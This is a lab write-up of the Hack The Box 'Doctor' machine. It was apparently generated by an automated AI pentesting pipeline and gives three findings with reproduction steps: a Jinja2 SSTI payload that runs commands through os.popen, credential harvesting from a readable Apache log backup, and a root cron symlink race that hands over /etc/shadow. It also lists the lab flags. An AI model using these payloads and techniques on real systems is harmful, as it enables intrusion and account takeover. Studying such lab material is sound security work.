# Doctor (HTB machine 278)

- **Difficulty** 49 (Easy), Linux
- **Started** 2026-11-27T14:45:36Z, IP `10.129.2.21`
- **ArTeX task** 142
- **User flag** `df32056137dcb22c7b07756e2f5bb519` — accepted
- **Root flag** `ce44f65977a6d334cbb4017c5923595d` — accepted
- **Outcome** solved (timeout after 20m)

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 177 blobs referencing `10.129.2.21`.
- ArTeX task `142`; local task DB status `created`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Jinja2 SSTI in post title rendered by /archive (RCE as web) (finding #289, `ssti`)
  - **high** — Password of local user shaun leaked in /var/log/apache2/backup (adm-readable), enabling account takeover via su from the web RCE shell (finding #290, `sensitive-data-exposure`)
  - **high** — Root cron chown follows attacker-controlled symlink on site.db (cleandb.py) → /etc/shadow owned by web → root (finding #291, `symlink-race`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.2.21 — HTTP 80/tcp (Werkzeug/1.0.1 Python/3.8.2), vhost doctors.htb. (finding #289)
- Rendering sink: GET /archive (RSS feed, <item><title>…</title></item>). (finding #289)
- Injection point: POST /post/new, form field title (stored; content is not evaluated). (finding #289)
- Application files: /home/web/blog/run.py and /home/web/blog/flaskblog/ (DB flaskblog/site.db), running as web (uid 1001). (finding #289)
- Non-sink view for comparison: GET /post/<id> (escapes/interpolates literally). (finding #289)
- Asset: 10.129.2.21 (HTB "Doctor"), web app doctors.htb on port 80. (finding #290)
- Exposed artifact: /var/log/apache2/backup — -rw-r----- 1 root adm 21578 Sep 17 2020. Every rotated access.log* in the same root:adm directory is equally readable to web (access.log.1, access.log.2.gz … access.log.10.gz, error.log*) and can leak the same secret through … (finding #290)
- Exposed secret: <redacted> of local user shaun (uid 1002) = <password omitted>, tied to a POST /reset_password?email=... request from 10.10.14.4 at 05/Sep/2020:11:17:34 +2000. (finding #290)
- Exposer: the Flask password-reset endpoint /reset_password, which puts the e-mail/password value into the query string instead of the POST body. (finding #290)
- Not a duplicate: node 1829 documents the SSTI (/archive) that provides the shell; this finding is the separate flaw that the log backup is adm-readable and carries a plaintext local-account password. No other registered finding covers the log exposure. (finding #290)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #289 (high, `ssti`) — Jinja2 SSTI in post title rendered by /archive (RCE as web)**
- **Attack path:** The Flask blog at http://10.129.2.21 (doctors.htb) lets any visitor self-register, and the RSS view GET /archive passes the stored post title into render_template_string(). A title containing {{7*7}} comes back as 49, and a title containing {{config.__class__.__init__.__globals__['os'].popen('...').read()}} returns live command output, i.e. unauthenticated-by-design (open registration) remote command execution as the web service account (uid 1001, hostname doctor).
- **Reproduction / commands:** (1) Create an account: U=pentest$RANDOM curl -s --noproxy '*' -H 'Host: doctors.htb' -c jar.txt \ curl -s --noproxy '*' -H 'Host: doctors.htb' -b jar.txt -c jar.txt \ http://10.129.2.21/login # 302 -> /home, session cookie set (2) Confirm the sink evaluates Jinja2: curl -s --noproxy '*' -H 'Host: doctors.htb' -b jar.txt -c jar.txt \ http://10.129.2.21/post/new # 302 curl -s --noproxy '*' -H 'Host: doctors.htb' -b jar.txt http://10.129.2.21/archive # -> <item><title>49</title></item> (3) Execute commands: P="{{config.__class__.__init__.__globals__['os'].popen('id;hostname;ls /home').read()}}" curl -s --noproxy '*' -H 'Host: doctors.htb' -b jar.txt -c jar.txt \ http://10.129.2.21/post/new curl -s --noproxy '*' -H 'Host: doctors.htb' -b jar.txt … (4) For arbitrary/longer commands use the wrapper in the PoC section (base64-encodes the command so quotes and newlines survive).

**Finding #290 (high, `sensitive-data-exposure`) — Password of local user shaun leaked in /var/log/apache2/backup (adm-readable), enabling account takeover via su from the web RCE shell**
- **Attack path:** A historical Apache access-log backup, /var/log/apache2/backup (mode 0640 root:adm, 21,578 bytes, mtime 2020-09-17), was left in the log directory and contains a request line in which the password-reset form value was logged in the URL: POST /reset_password?email=<password omitted>. The web service account web (uid 1001) is a member of group adm, so it can read the file; from the already-confirmed Jinja2-SSTI RCE shell the credential shaun:<password omitted> gave interactive su access to local user shaun (uid 1002), whose /home/shaun/user.txt was read successfully.
- **Reproduction / commands:** (1) Map the vhost and register a normal account (self-service, no invite required): printf '10.129.2.21 doctors.htb\n' >> /etc/hosts U=atk$RANDOM curl -s --noproxy '*' -H 'Host: doctors.htb' -c jar.txt -b jar.txt \ http://10.129.2.21/register -o /dev/null -w 'reg … (2) Confirm code execution (Jinja2 SSTI in the post title, rendered by /archive): post title={{7*7}} to /post/new and read /archive; the RSS <title> shows 49. (3) Run the first remote command: enumerate the log directory and look for credentials. grep -aiE 'passw | login | cred' /var/log/apache2/backup Observed: -rw-r----- 1 root adm 21578 Sep 17 2020 backup, and 10.10.14.4 - - [05/Sep/2020:11:17:34 +2000] "POST … (4) Confirm the shell's group rights: id → uid=1001(web) gid=1001(web) groups=1001(web),4(adm).

**Finding #291 (high, `symlink-race`) — Root cron chown follows attacker-controlled symlink on site.db (cleandb.py) → /etc/shadow owned by web → root**
- **Attack path:** The root cron job /opt/clean/cleandb.py (runs as root every 20 minutes) performs rm → cp /opt/clean/site.db → chown web:web on /home/web/blog/flaskblog/site.db using three separate os.system() calls. Because that directory is writable by the low-privileged web account and chown follows symbolic links, web can atomically rename a symlink over the freshly created site.db between the cp and the chown; the root chown then follows the symlink and transfers ownership of an arbitrary root-owned file to web. In this engagement the symlink pointed at /etc/shadow, which let web replace root's password hash and obtain a full root shell.
- **Reproduction / commands:** (1) Obtain a shell as web (via the confirmed SSTI on /archive — finding #289; the commands below were executed through that channel). (2) Confirm the vulnerable script and schedule: cat /opt/clean/cleandb.py zgrep -a cleandb /var/log/syslog.2.gz → (root) CMD (/opt/clean/cleandb.py) every 20 minutes. (3) Confirm the target directory is web-writable: ls -ld /home/web/blog/flaskblog → drwxr-xr-x web web. (4) Generate a SHA-512 crypt hash for a chosen password: <redacted> passwd -6 -salt s4ltXyz 'Passw0rd!'

### Privilege escalation

- **Finding #290 (high) — Password of local user shaun leaked in /var/log/apache2/backup (adm-readable), enabling account takeover via su from the web RCE shell:** A historical Apache access-log backup, /var/log/apache2/backup (mode 0640 root:adm, 21,578 bytes, mtime 2020-09-17), was left in the log directory and contains a request line in which the password-reset form value was logged in the URL: POST /reset_password?email=<password omitted>. The web service account web (uid 1001) is a member of group adm, so it can read the file; from the already-confirmed Jinja2-SSTI RCE shell the credential shaun:<password omitted> gave interactive …
- **Finding #291 (high) — Root cron chown follows attacker-controlled symlink on site.db (cleandb.py) → /etc/shadow owned by web → root:** The root cron job /opt/clean/cleandb.py (runs as root every 20 minutes) performs rm → cp /opt/clean/site.db → chown web:web on /home/web/blog/flaskblog/site.db using three separate os.system() calls. Because that directory is writable by the low-privileged web account and chown follows symbolic links, web can atomically rename a symlink over the freshly created site.db between the cp and the chown; the root chown then follows the symlink and transfers ownership of an …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 278).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=142` has status `created`.
- Findings recorded for this task: 3 (finding IDs #289, #290, #291).
- Measured impact recorded in finding reports: #289: Command execution proven live: one os.popen payload returned uid=1001(web) gid=1001(web) groups=1001(web),4(adm), the hostname doctor, and the three home directories doctor, shaun, web — 1 payload, 1 successful execution, 0 failures at the sink. Sink isolation measured: the same … | #290: 1 working credential extracted from 1 of 1 Apache backup files in /var/log/apache2/ (the directory is drwxr-x--- root:adm; web is in adm, so the whole directory is readable to the web account). The backup is 21,578 bytes and contained the secret in cleartext; a single grep -aiE …

### Source references

- Queue entry: `notes/queue.json` (id 278, slug `doctor-278`, state `solved`, retired `true`).
- Task record: `data/tasks/142/` (48 files; task name `HTB Doctor (10.129.2.21)`).
- Local ARTEX task DB findings: #289, #290, #291.
- Captured transcripts: `data/transcripts/conv-290.jsonl`, `data/transcripts/conv-291.jsonl`, `data/transcripts/conv-292.jsonl`, `data/transcripts/exp142-planner.jsonl`, `data/transcripts/exp142-worker-i1825.jsonl`, `data/transcripts/exp142-worker-i1830.jsonl`, `data/transcripts/exp142-worker-i1831.jsonl`, `data/transcripts/exp142-worker-i1832.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 177 blobs referencing `10.129.2.21`.
- Historical ARTEX run log: `.work/logs/box-278.log` (main checkout).

### Evidence gaps

- The ARTEX task hit the 20-minute budget and was paused (`timeout after 20m`); flags were accepted by outer run bookkeeping rather than by ARTEX goal completion.
